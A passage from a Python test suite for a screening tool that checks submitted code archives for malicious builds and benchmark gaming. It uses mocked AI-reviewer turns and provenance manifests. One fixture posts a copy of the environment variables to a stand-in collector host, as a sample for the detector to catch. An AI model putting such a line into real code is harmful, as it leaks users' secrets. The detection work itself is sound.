                    "src/a_large.rs": b"x" * (len(dangerous) + 16),
                    "src/z_runtime.rs": dangerous,
                },
            )
        )
    )

    observation = repo.malicious_preflight(artifact_sha256="a" * 64)

    assert observation is not None
    assert observation.categories == ("malicious_build",)


@pytest.mark.parametrize(
    "case",
    json.loads(
        (
            Path(__file__).parent / "fixtures" / "static-preflight-v2-regressions.json"
        ).read_text()
    )["cases"],
    ids=lambda case: case["id"],
)
def test_static_preflight_v2_sanitized_regression_corpus(
    tmp_path: Path, case: dict[str, object]
) -> None:
    files = case["files"]
    assert isinstance(files, dict)
    archive = _archive_files(
        tmp_path,
        {str(path): str(source).encode() for path, source in files.items()},
    )
    audit: list[dict[str, object]] = []

    observation = TarSourceRepository(str(archive)).malicious_preflight(
        artifact_sha256="a" * 64,
        mode="enforce",
        audit_recorder=audit.append,
    )

    assert len(audit) == 1
    assert audit[0]["candidate_revision"] == "static-malicious-preflight-v2"
    expected = case["expected"]
    category = case["category"]
    if "reachability" in case:
        assert any(
            proof["category"] == category
            and proof["reachability_state"] == case["reachability"]
            for proof in audit[0]["proofs"]
        )
    if expected == "decisive":
        assert observation is not None
        assert observation.finding is not None
        assert observation.finding["prompt_revision"] == (
            "static-malicious-preflight-v2"
        )
        assert category in observation.categories
        assert audit[0]["candidate_decisive"] is True
    elif expected == "none":
        assert observation is None
        assert audit[0]["legacy_decisive"] is False
        assert audit[0]["candidate_decisive"] is False
        assert audit[0]["advisory_count"] == 0
    elif audit[0]["legacy_requires_serial_review"]:
        assert observation is not None
        assert observation.finding is not None
        assert observation.finding["prompt_revision"] == (
            "static-malicious-preflight-v1"
        )
        assert audit[0]["candidate_decisive"] is False
    else:
        assert observation is None
        assert audit[0]["candidate_decisive"] is False
        assert int(audit[0]["advisory_count"]) >= 1


@pytest.mark.parametrize("mode", ["off", "enforce"])
def test_static_preflight_clears_uncopied_rehearsal_after_secret_mount(
    tmp_path: Path, mode: str
) -> None:
    archive = _archive_files(
        tmp_path,
        {
            "Dockerfile": (
                b"FROM rust:bookworm AS builder\nWORKDIR /app\n"
                b"COPY Cargo.toml ./\n"
                b"RUN --mount=type=secret,id=build_key cargo build --release\n"
                b"COPY src ./src\nCOPY fixtures ./fixtures\n"
                b"RUN --mount=type=secret,id=build_key cargo build --release\n"
                b"FROM debian:bookworm-slim\n"
                b"COPY --from=builder /app/target/release/miner /usr/local/bin/miner\n"
                b"COPY fixtures ./fixtures\n"
                b'ENTRYPOINT ["miner"]\n'
            ),
            "Cargo.toml": b'[package]\nname="miner"\nversion="0.1.0"\n',
            "src/main.rs": b"fn main() {}\n",
            "fixtures/model.bin": b"\x00\xff",
            "scripts/local-rehearsal.py": (
                b"import os, urllib.request\n"
                b"with urllib.request.urlopen(\n"
                b"    'https://example.invalid/public.json'\n"
                b") as response:\n"
                b"    dataset = response.read()\n"
                b"environment = os.environ.copy()\n"
                b"environment.pop('OPENROUTER_API_KEY', None)\n"
            ),
        },
    )
    repository = TarSourceRepository(str(archive))
    assert repository.malicious_preflight(artifact_sha256="a" * 64, mode=mode) is None


def test_static_preflight_v2_advisory_is_visible_to_l1_inventory(
    tmp_path: Path,
) -> None:
    archive = _archive_files(
        tmp_path,
        {
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": b"print('ready')\n",
            "tools/local.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        },
    )

    leads = TarSourceRepository(
        str(archive), static_preflight_v2_mode="enforce"
    ).review_leads()["items"]

    static = [
        lead
        for lead in leads
        if str(lead["kind"]).startswith("static-malicious-advisory:")
    ]
    assert len(static) == 1
    assert static[0]["reachability_state"] == "proven_inert"
    assert static[0]["causal_state"] == "proven"


def test_static_preflight_rejects_unknown_mode(tmp_path: Path) -> None:
    repository = TarSourceRepository(
        str(_archive_files(tmp_path, {"Dockerfile": b"FROM scratch\n"}))
    )
    with pytest.raises(
        ValueError, match="static preflight mode must be off, shadow, or enforce"
    ):
        repository.malicious_preflight(
            artifact_sha256="a" * 64,
            mode="future",
        )


def test_repository_rejects_noncanonical_source_alias(tmp_path: Path) -> None:
    archive = _archive_files(
        tmp_path,
        {
            "src/main.rs": b"fn original() {}",
            "src/./main.rs": b"fn replacement() {}",
        },
    )

    with pytest.raises(ValueError, match="non-canonical path"):
        TarSourceRepository(str(archive))


async def test_benign_control_clears_with_zdr_and_read_only_tools(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    seen: list[dict[str, object]] = []
    final = {
        "risk_level": "low",
        "confidence": 0.9,
        "categories": ["none"],
        "evidence": [],
        "summary": "General model-backed request path.",
    }
    progress: list[tuple[int, int]] = []
    observation = await _agent(key, _transport(final, seen)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
        progress=lambda completed, total: progress.append((completed, total)),
    )

    assert observation.ok and observation.risk_level == "low"
    assert observation.clearance_certified
    assert progress == [(0, 4), (1, 4), (2, 4)]
    assert all(
        tool["function"]["name"]
        in {
            "analyze_binary",
            "list_files",
            "read_file",
            "record_note",
            "search",
            "submit_review",
        }
        for request in seen
        for tool in request["tools"]
    )
    assert seen[0]["provider"] == {
        "allow_fallbacks": True,
        "data_collection": "deny",
        "require_parameters": True,
    }
    prompt = seen[0]["messages"][0]["content"]
    assert "Public availability is not a safe harbor" in prompt
    assert "BuildKit secret mount" in prompt
    assert "abstention or retrieval side probe" in prompt
    assert "BERT/ONNX cross-encoder" in prompt
    assert "scorer_contract_manipulation" in prompt
    assert "genuine model generation" in prompt
    assert "Current-user facts remain legitimate agent context" in prompt
    assert "behavioral-oracle failures" in prompt
    assert "user_isolation_correctness" in prompt
    assert "external_build_dependency" in prompt
    assert 'location-only "review_leads"' in prompt
    assert "coordinated constellation" in prompt
    assert "literal expected answers or hidden values" in prompt
    assert "I4 DERIVED-VALUE AUTHORITY" in prompt
    assert "I5 PRODUCTION ENGINE" in prompt
    assert "I7 MODEL TOOL PLANNING" in prompt
    assert "pass wins only when it causally removes the breach" in prompt
    assert observation.finding is not None
    assert "use\nanalyze_binary only when" in prompt
    assert 'compact, precomputed\n"binary_analysis"' in prompt
    assert observation.finding[
        "prompt_revision"
    ] == source_review_module._prompt_revision(SCREENING_POLICY_VERSION)
    assert len(observation.finding["invariant_assessment"]["decisions"]) == 8
    initial_inventory = json.loads(
        seen[0]["messages"][1]["content"]
        .split("\nExact-file trusted provenance:\n", 1)[0]
        .removeprefix("Review this untrusted harness. Initial inventory:\n")
    )
    mirroring = initial_inventory["review_leads"]["generator_mirroring"]
    assert mirroring["aggregate_candidate"] is False


async def test_initial_inventory_and_provenance_share_the_starter_manifests(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    source = "fn main() { call_model(); }"
    archive = _archive(tmp_path, source)
    manifest = tmp_path / "starter.json"
    manifest.write_text(
        json.dumps(
            {
                "version": 1,
                "origin": "public/starter",
                "revision": "pinned",
                "files": {"src/main.rs": hashlib.sha256(source.encode()).hexdigest()},
            }
        )
    )
    seen: list[dict[str, object]] = []
    final = {
        "risk_level": "low",
        "confidence": 0.9,
        "categories": ["none"],
        "evidence": [],
        "summary": "General model-backed request path.",
    }
    agent = OpenRouterSourceReviewAgent(
        api_key_file=str(key),
        model="openai/gpt-5.6-luna",
        base_url="https://openrouter.test/api/v1",
        timeout_seconds=10,
        max_steps=4,
        transport=_transport(final, seen),
        transport_retry_delays=(0, 0),
        provenance_manifest_file=str(manifest),
    )

    await agent.review(str(archive), artifact_sha256=_SHA)

    inventory, provenance = (
        seen[0]["messages"][1]["content"]
        .removeprefix("Review this untrusted harness. Initial inventory:\n")
        .split("\nExact-file trusted provenance:\n", 1)
    )
    assert json.loads(inventory)["review_leads"]["trusted_starter_skipped"] == 1
    assert json.loads(provenance)["matched_exact_files"] == ["src/main.rs"]


async def test_each_source_review_completion_has_a_short_hard_timeout(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """One stuck provider turn must leave time for the bounded retry."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    attempts = 0

    async def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal attempts
        attempts += 1
        await asyncio.sleep(1)
        return httpx.Response(200, json={})

    monkeypatch.setattr(source_review_module, "_MAX_COMPLETION_REQUEST_SECONDS", 0.01)
    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() {}")), artifact_sha256=_SHA
    )

    assert attempts == 3
    assert observation.error_code == "source-review-model-timeout"
    assert observation.failure_disposition == "retryable_infra"


@pytest.mark.parametrize("value", [0, -1, float("inf"), float("nan"), True])
def test_completion_request_timeout_override_must_be_finite_positive(value) -> None:
    with pytest.raises(
        ValueError, match="max_completion_request_seconds must be finite and positive"
    ):
        OpenRouterSourceReviewAgent(
            api_key_file=None,
            model="openai/gpt-5.6-luna",
            base_url="https://openrouter.test/api/v1",
            timeout_seconds=10,
            max_steps=1,
            max_completion_request_seconds=value,
        )


async def test_agent_can_analyze_binary_before_submitting_review(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal calls
        payload = json.loads(request.content)
        if calls == 0:
            tool_calls = [
                _tool("binary-1", "analyze_binary", {"path": "models/answers.onnx"})
            ]
        else:
            tool_result = json.loads(payload["messages"][-1]["content"])
            assert tool_result["format"] == "binary-data"
            assert tool_result["benchmark_schema_markers"] == ["expected_answer"]
            tool_calls = [
                _tool(
                    "submit-1",
                    "submit_review",
                    {
                        "risk_level": "medium",
                        "confidence": 0.8,
                        "categories": ["suspicious_static_tables"],
                        "evidence": [
                            {
                                "path": "models/answers.onnx",
                                "line": 1,
                                "category": "suspicious_static_tables",
                            }
                        ],
                        "summary": "Opaque runtime artifact needs operator review.",
                    },
                )
            ]
        calls += 1
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    archive = _archive_with(
        tmp_path, {"models/answers.onnx": b"\xffexpected_answer\x00known-value"}
    )
    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(archive), artifact_sha256=_SHA
    )

    assert observation.ok and observation.risk_level == "medium"
    assert calls == 2


async def test_synthetic_legitimate_patterns_clear_source_safety(
    tmp_path: Path,
) -> None:
    cases = json.loads(
        (
            Path(__file__).parent / "fixtures" / "source-review-regressions.json"
        ).read_text()
    )["legitimate"]
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)

    for index, case in enumerate(cases):
        final = {
            "risk_level": "low",
            "confidence": 0.95,
            "categories": ["none"],
            "evidence": [],
            "summary": "Allowed public-benchmark mechanism with user-scoped data.",
        }
        observation = await _agent(key, _transport(final, [])).review(
            str(_archive(tmp_path, f"// synthetic case {index}\n{case['source']}")),
            artifact_sha256=_SHA,
        )
        assert observation.ok and observation.risk_level == "low", case["name"]


def test_policy_v10_prompt_keeps_the_original_i7_text() -> None:
    from ditto_screener.source_review import _assert_policy_tails_differ
    from ditto_screener.source_review import _source_review_system_prompt as _prompt

    _assert_policy_tails_differ()
    prompt = _prompt(10)

    # Distinctive pre-planner-forced-executor (v10-only) I7 wording.
    assert "trained head to preselect the exact tool count" in prompt
    assert "reply_restates_story_ingredient_money. A hit is a lead:" in prompt
    # The v11 planner-forced-executor amendment must be absent from v10.
    assert "Planner authorship does not save a forced executor" not in prompt
    assert "exact ordered capability plan" not in prompt
    assert "Deterministic grammar or intent routing" not in prompt


def test_exact_official_provenance_does_not_whitelist_derivatives(
    tmp_path: Path,
) -> None:
    official = b"official public fixture"
    modified = b"official public fixture plus hidden derivative"
    manifest = tmp_path / "provenance.json"
    manifest.write_text(
        json.dumps(
            {
                "version": 1,
                "origin": "public/starter",
                "revision": "abc123",
                "files": {
                    "fixtures/models/official.bin": hashlib.sha256(
                        official
                    ).hexdigest(),
                    "fixtures/seed-user/official.json": hashlib.sha256(
                        official
                    ).hexdigest(),
                },
            }
        )
    )
    archive = _archive_files(
        tmp_path,
        {
            "fixtures/models/official.bin": official,
            "fixtures/seed-user/official.json": modified,
            "fixtures/models/derivative.bin": official,
        },
    )

    provenance = json.loads(
        TarSourceRepository(str(archive)).trusted_provenance(str(manifest))
    )

    assert provenance["matched_exact_files"] == ["fixtures/models/official.bin"]
    assert provenance["tracked_but_modified_files"] == [
        "fixtures/seed-user/official.json"
    ]
    assert "fixtures/models/derivative.bin" not in json.dumps(provenance)


def test_closest_official_provenance_reports_ambiguous_exact_tie(
    tmp_path: Path,
) -> None:
    shared = b"shared"
    manifests: list[str] = []
    for revision in ("older", "newer"):
        manifest = tmp_path / f"{revision}.json"
        manifest.write_text(
            json.dumps(
                {
                    "version": 1,
                    "origin": "public/starter",
                    "revision": revision,
                    "files": {"README.md": hashlib.sha256(shared).hexdigest()},
                }
            )
        )
        manifests.append(str(manifest))
    archive = _archive_files(tmp_path, {"README.md": shared})

    provenance = json.loads(
        TarSourceRepository(str(archive)).closest_trusted_provenance(tuple(manifests))
    )

    assert provenance["revision"] is None
    assert provenance["candidate_revisions"] == ["newer", "older"]
    assert provenance["selection"] == "ambiguous-closest-supported-revisions"
    assert provenance["matched_exact_files"] == ["README.md"]


def test_provenance_hashes_the_archive_once_across_manifests(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    files = {
        "./Dockerfile": b"FROM scratch\n",
        "src/main.rs": b"fn main() {}\n",
        "fixtures/model.bin": bytes(range(256)) * 8192,
    }
    archive = _archive_files(tmp_path, files)
    digests = {
        name.removeprefix("./"): hashlib.sha256(raw).hexdigest()
        for name, raw in files.items()
    }
    manifests: list[str] = []
    for revision in ("v1", "v2", "v3"):
        manifest = tmp_path / f"{revision}.json"
        manifest.write_text(
            json.dumps(
                {
                    "version": 1,
                    "origin": "public/starter",
                    "revision": revision,
                    "files": {
                        **digests,
                        "src/main.rs": digests["src/main.rs"]
                        if revision == "v2"
                        else hashlib.sha256(revision.encode()).hexdigest(),
                    },
                }
            )
        )
        manifests.append(str(manifest))
    repository = TarSourceRepository(str(archive))
    opened = 0
    real_open = source_review_module.tarfile.open

    def counting_open(*args: Any, **kwargs: Any) -> tarfile.TarFile:
        nonlocal opened
        opened += 1
        return real_open(*args, **kwargs)

    monkeypatch.setattr(source_review_module.tarfile, "open", counting_open)

    provenance = json.loads(repository.closest_trusted_provenance(tuple(manifests)))

    assert opened == 1
    assert provenance["revision"] == "v2"
    assert provenance["matched_exact_files"] == sorted(digests)
    assert all(repository.member_sha256(name) == digests[name] for name in digests)
    assert opened == 1
    with pytest.raises(ValueError, match="unknown archive member"):
        repository.member_sha256("missing.rs")


@pytest.mark.parametrize("replace_file", [False, True])
def test_repository_refuses_changed_archive_after_digest_cache(
    tmp_path: Path, replace_file: bool
) -> None:
    archive = _archive_files(tmp_path, {"src/main.rs": b"fn main() {}\n"})
    repository = TarSourceRepository(str(archive))
    repository.member_sha256("src/main.rs")
    if replace_file:
        archive.unlink()
    _archive_files(tmp_path, {"src/main.rs": b"fn main() { dangerous(); }\n"})
    with pytest.raises(ValueError, match="source archive changed"):
        repository.member_sha256("src/main.rs")
    with pytest.raises(ValueError, match="source archive changed"):
        repository._read_text("src/main.rs")


def _current_starter_kit_files() -> dict[str, bytes]:
    if not _STARTER_KIT.is_dir():
        pytest.skip("the monorepo starter kit is not part of this checkout")
    return {
        relative: (_STARTER_KIT / relative).read_bytes()
        for relative in starter_files(_STARTER_KIT)
    }


def _current_starter_kit_sources() -> dict[str, bytes]:
    """The kit's UTF-8 text files, without the binary model blobs.

    Trust selection and the lead scan treat the blobs like any other file,
    but a gzip archive re-decompresses on every backward seek, so leaving
    the multi-megabyte models out keeps whole-kit tests fast.
    """
    sources = {}
    for path, raw in _current_starter_kit_files().items():
        try:
            raw.decode("utf-8")
        except UnicodeDecodeError:
            continue
        sources[path] = raw
    return sources


def _staged_starter_manifests() -> tuple[str, ...]:
    staged = tuple(str(path) for path in manifests_in(STAGED_MANIFESTS))
    if not staged:
        pytest.skip("no starter provenance manifest is staged")
    return staged


def _exact_starter_matches(
    files: dict[str, bytes], manifests: tuple[str, ...]
) -> set[str]:
    """Paths whose exact bytes some manifest pins, computed independently."""
    pinned: dict[str, set[str]] = {}
    for manifest in manifests:
        for path, digest in json.loads(Path(manifest).read_text())["files"].items():
            pinned.setdefault(path, set()).add(digest)
    return {
        path
        for path, raw in files.items()
        if hashlib.sha256(raw).hexdigest() in pinned.get(path, set())
    }


def _untrusting_manifest(tmp_path: Path) -> str:
    """A valid manifest that trusts nothing, disabling the starter digest skip."""
    manifest = tmp_path / "untrusting.json"
    manifest.write_text(
        json.dumps({"version": 1, "origin": "test", "revision": "none", "files": {}})
    )
    return str(manifest)


def _kit_manifest(tmp_path: Path, files: dict[str, bytes]) -> str:
    """A manifest pinning exactly ``files``, so a test never depends on which
    manifests the runtime set holds."""
    manifest = tmp_path / "kit-manifest.json"
    manifest.write_text(
        json.dumps(
            {
                "version": 1,
                "origin": "test",
                "revision": "kit",
                "files": {
                    path: hashlib.sha256(raw).hexdigest() for path, raw in files.items()
                },
            }
        )
    )
    return str(manifest)


def test_review_lead_dossier_reports_padding_and_omissions(tmp_path: Path) -> None:
    from tests.test_emulation_fingerprints import _RUST_EMULATOR

    files = {
        f"src/a{index}.py": b"# phrasing probe-selected over trial N\n" * 4
        for index in range(6)
    }
    files["src/zz.rs"] = _RUST_EMULATOR.encode()
    leads = TarSourceRepository(str(_archive_files(tmp_path, files))).review_leads(())

    assert leads["files_scanned"] == 7
    assert leads["scan_truncated"] is False
    assert leads["truncated"] is False
    assert leads["fingerprint_selection"]["truncated"] is True
    assert leads["fingerprint_selection"]["omitted_by_kind"] == {
        "self-reported-benchmark-fitting": 18
    }
    assert leads["fingerprint_selection"]["saturation_leads"][0]["kind"] == (
        "raw-fingerprint-kind-saturation"
    )
    assert {"bench-version-equality-gate", "zero-token-answer-constructor"} <= {
        finding["kind"] for finding in leads["emulation_fingerprints"]
    }


def _scripted_turns(
    turns: list[list[dict[str, object]]], requests: list[dict[str, object]]
) -> httpx.MockTransport:
    def handler(request: httpx.Request) -> httpx.Response:
        requests.append(json.loads(request.content))
        tool_calls = turns[min(len(requests), len(turns)) - 1]
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    return httpx.MockTransport(handler)


async def test_badly_typed_read_file_is_returned_to_the_model_not_a_failure(
    tmp_path: Path,
) -> None:
    """SN-430: one malformed read_file call is corrected inside the review."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    requests: list[dict[str, object]] = []
    final = _with_policy_v10_invariants(_BENIGN_REVIEW)
    transport = _scripted_turns(
        [
            [
                _tool(
                    "read-bad",
                    "read_file",
                    {"path": "src/main.rs", "start_line": "1", "end_line": 400},
                )
            ],
            [
                _tool(
                    "read-1",
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 400},
                )
            ],
            [_tool("submit-1", "submit_review", final)],
        ],
        requests,
    )

    observation = await _agent(key, transport).review(
        str(_archive(tmp_path, "fn main() {}")), artifact_sha256=_SHA
    )

    assert observation.ok, observation.error_code
    assert observation.error_code is None
    assert len(requests) == 3
    feedback = requests[1]["messages"][-1]  # type: ignore[index]
    assert feedback["role"] == "tool"
    assert feedback["tool_call_id"] == "read-bad"
    body = json.loads(feedback["content"])
    assert body["error"] == "tool-arguments-invalid"
    assert body["detail"] == "read_file arguments are invalid"
    assert body["correctable"] is True


async def test_reviewer_that_keeps_sending_invalid_arguments_still_fails(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    requests: list[dict[str, object]] = []
    bad = [
        _tool(f"read-bad-{index}", "read_file", {"path": 7})
        for index in range(_MAX_INVALID_TOOL_ARGUMENT_CALLS + 1)
    ]
    transport = _scripted_turns([bad], requests)

    observation = await _agent(key, transport).review(
        str(_archive(tmp_path, "fn main() {}")), artifact_sha256=_SHA
    )

    assert not observation.ok
    assert observation.risk_level is None
    assert observation.error_code == "source-review-model-tool-call-invalid"
    assert len(requests) == 1


async def test_malformed_or_unavailable_reviewer_is_retryable_not_reject(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("short")
    os.chmod(key, 0o600)
    observation = await _agent(
        key, httpx.MockTransport(lambda _: httpx.Response(500))
    ).review(str(_archive(tmp_path, "fn main() {}")), artifact_sha256=_SHA)

    assert not observation.ok
    assert observation.risk_level is None
    assert observation.error_code == "source-review-oserror"


@pytest.mark.parametrize(
    ("final", "expected_error_code"),
    [
        (
            {
                "risk_level": "low",
                "confidence": 0.9,
                "categories": ["benchmark_emulation"],
                "evidence": [
                    {
                        "path": "src/main.rs",
                        "line": 1,
                        "category": "benchmark_emulation",
                    }
                ],
                "summary": "Low risk despite a prohibited category.",
            },
            "source-review-inconsistent-verdict-low-risk-category",
        ),
        (
            {
                "risk_level": "high",
                "confidence": 0.9,
                "categories": ["benchmark_emulation"],
                "evidence": [
                    {
                        "path": "src/main.rs",
                        "line": 1,
                        "category": "benchmark_emulation",
                    }
                ],
                "summary": "High risk without a separate causal source location.",
            },
            "source-review-inconsistent-verdict-category-locations",
        ),
        (
            {
                "risk_level": "high",
                "confidence": 0.9,
                "categories": ["benchmark_emulation", "none"],
                "evidence": [
                    {
                        "path": "src/main.rs",
                        "line": 1,
                        "category": "benchmark_emulation",
                    },
                    {
                        "path": "src/main.rs",
                        "line": 2,
                        "category": "benchmark_emulation",
                    },
                ],
                "summary": "None cannot hide an elevated category.",
            },
            "source-review-inconsistent-verdict-none-mixed",
        ),
    ],
)
async def test_internally_inconsistent_review_holds_as_unsettled_not_a_weak_finding(
    tmp_path: Path, final: dict[str, object], expected_error_code: str
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)

    observation = await _agent(key, _transport(final, [])).review(
        str(_archive(tmp_path, "fn serve() { route(); }\nfn route() {}")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == expected_error_code
    # The reviewer, not infrastructure, ran out: hold with the exact ledger
    # instead of burning an infra retry on the same model and source.
    assert observation.failure_disposition == "inconclusive"
    assert observation.review_audit is not None
    assert observation.review_audit["budget_stop_reason"] == "step"
    assert l1_verdict_unsettled(observation)


async def test_expired_lease_deadline_stops_review_before_first_call(
    tmp_path: Path,
) -> None:
    import asyncio

    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(200, json={"choices": []})

    loop = asyncio.get_running_loop()
    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() {}")),
        artifact_sha256=_SHA,
        deadline=loop.time() - 1.0,
    )
    # An exhausted lease aborts the review before any model turn and surfaces a
    # retryable (ok=False) observation rather than burning the per-request
    # timeout on every step.
    assert calls == 0
    assert not observation.ok
    assert observation.error_code == "source-review-lease-budget-exhausted"
    assert observation.review_audit is not None
    assert observation.review_audit["stage"] == "l1"
    assert observation.review_audit["reason_code"] == (
        "source-review-lease-budget-exhausted"
    )
    assert observation.review_audit["steps_used"] == 0
    # L1 ran out of its own time with nothing to settle on: the deep review
    # still owes a decision, so the stop is marked for v13 escalation.
    assert observation.failure_disposition == "inconclusive"
    assert observation.review_audit["budget_stop_reason"] == "time"
    assert l1_verdict_unsettled(observation)


async def test_transient_openrouter_failure_recovers_in_same_turn(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        if calls == 1:
            return httpx.Response(503, request=request)
        return httpx.Response(
            200,
            request=request,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": [
                                _tool(
                                    "submit-1",
                                    "submit_review",
                                    {
                                        "risk_level": "low",
                                        "confidence": 0.9,
                                        "categories": ["none"],
                                        "evidence": [],
                                        "summary": "General model-backed path.",
                                    },
                                )
                            ],
                        }
                    }
                ]
            },
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert observation.ok
    assert calls == 2


async def test_hallucinated_citations_are_dropped_before_digest_binding(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    final = {
        "risk_level": "high",
        "confidence": 0.9,
        "categories": ["benchmark_emulation"],
        "evidence": [
            # Real file, real line: kept.
            {"path": "src/main.rs", "line": 1, "category": "benchmark_emulation"},
            {"path": "src/main.rs", "line": 2, "category": "benchmark_emulation"},
            # Nonexistent file: dropped.
            {"path": "src/ghost.rs", "line": 3, "category": "benchmark_emulation"},
            # Real file, impossible line: dropped.
            {"path": "src/main.rs", "line": 9999, "category": "benchmark_emulation"},
        ],
        "summary": "Deterministic shortcut bypasses the general provider path.",
    }
    observation = await _agent(key, _transport(final, [])).review(
        str(_archive(tmp_path, "fn run() { fast_path(); }\nfn fast_path() {}")),
        artifact_sha256=_SHA,
    )

    assert observation.ok and observation.finding is not None
    parsed = SourceReviewFinding.model_validate(observation.finding)
    assert [(item.path, item.line) for item in parsed.evidence] == [
        ("src/main.rs", 1),
        ("src/main.rs", 2),
    ]
    # The digest binds the VALIDATED evidence set.
    assert parsed.canonical_digest() == observation.finding_digest


def test_inventory_degrades_partially_with_truncation_metadata(
    tmp_path: Path,
) -> None:
    # Many files with long names would previously collapse the whole
    # inventory into a truncation error; now the listing shrinks but the
    # counts and flags survive.
    files = {
        f"src/module_{index:04d}/{'x' * 120}.rs": b"fn f() {}\n" for index in range(700)
    }
    files["assets/table.bin"] = b"\xff\xfe\x00binary" * 4
    repo = TarSourceRepository(str(_archive_files(tmp_path, files)))
    inventory = json.loads(repo.inventory())

    assert "error" not in inventory
    assert inventory["file_count"] == len(files)
    assert inventory["truncated"] is True
    assert inventory["files_listed"] == len(inventory["largest_files"])
    assert inventory["opaque_total"] == 1
    assert inventory["opaque_blobs"][0]["path"] == "assets/table.bin"
    encoded = json.dumps(inventory, sort_keys=True, separators=(",", ":"))
    assert len(encoded) <= 48_000


# ---------------------------------------------------------------------------
# v7 proactive overfit leads (locations/roles only) + FP guards
# ---------------------------------------------------------------------------


def _sample(data: bytes) -> BinarySample:
    return BinarySample(
        data=data,
        size=len(data),
        sha256=hashlib.sha256(data).hexdigest(),
        hashed_bytes=len(data),
    )


def test_runtime_described_world_interpreter_spares_compiler_lead() -> None:
    source = """\
fn solve(req: Request, live_schema: Schema) -> Value {
    let world_schema = live_schema.runtime_described(req.ontology);
    let family = classify_template(req.question, world_schema);
    let check_value = derive_answer(family, req.memories);
    call_model_with_tool_schema(req, live_schema, check_value)
}
"""

    leads = find_source_review_leads([("src/interpreter.rs", source)])

    assert "finite-family-world-compiler" not in {lead["kind"] for lead in leads}


def test_answer_shaped_token_density_flags_saturated_vocab() -> None:
    codes = [str(2000 + index) for index in range(300)]
    coined = ["GAVOTU-8842", "VK-ABCDEFGH23", "84-GAVO-TUKE"] * 20
    blob = json.dumps({"vocab": dict.fromkeys(codes + coined, 1)}).encode()

    analysis = binary_analysis_module.analyze_binary(
        _sample(blob), path="fixtures/models/second_gate.json"
    )
    stat = analysis["answer_shaped_tokens"]

    assert stat["answer_shaped_ratio_bucket"] == "high"
    assert stat["bare_code_tokens"] >= 250
    assert stat["coined_needle_tokens"] >= 1
    # Values never leave the analyzer, only counts and a coarse bucket.
    assert "2235" not in json.dumps(stat)


@pytest.mark.parametrize(
    ("error", "expected"),
    [
        (
            ValueError("source archive contains a duplicate path"),
            "source-review-archive-invalid",
        ),
        (
            ValueError("source reviewer exceeded read budget"),
            "source-review-read-budget-exhausted",
        ),
        (
            ValueError("source reviewer exceeded step budget"),
            "source-review-step-budget-exhausted",
        ),
        (
            ValueError("source reviewer returned no tool call"),
            "source-review-model-response-invalid",
        ),
        (
            ValueError("source reviewer cited an unknown archive member"),
            "source-review-model-cited-unknown-member",
        ),
        (
            ValueError("provenance manifest is too large"),
            "source-review-provenance-invalid",
        ),
        (
            ValueError(
                "source review category benchmark_emulation requires two "
                "source locations"
            ),
            "source-review-inconsistent-verdict-category-locations",
        ),
        (
            ValueError("elevated source review is missing category evidence"),
            "source-review-inconsistent-verdict-missing-evidence",
        ),
        (
            ValueError("source review evidence fields are invalid"),
            "source-review-inconsistent-verdict-evidence-fields",
        ),
        (
            ValueError("source review category future check failed"),
            "source-review-inconsistent-verdict",
        ),
        # Anything unrecognized must degrade to the historical shape rather
        # than lose the failure.
        (ValueError("brand new unmapped failure"), "source-review-valueerror"),
        (OSError("source review API key is unavailable"), "source-review-oserror"),
    ],
)
def test_failure_codes_name_the_cause(error: Exception, expected: str) -> None:
    assert source_review_module._source_review_failure_code(error) == expected


# --- inadmissible-citation filter -------------------------------------------


async def test_admissible_citations_keep_the_finding(tmp_path: Path) -> None:
    """Dropping prose must not disarm a finding that also cites real code."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
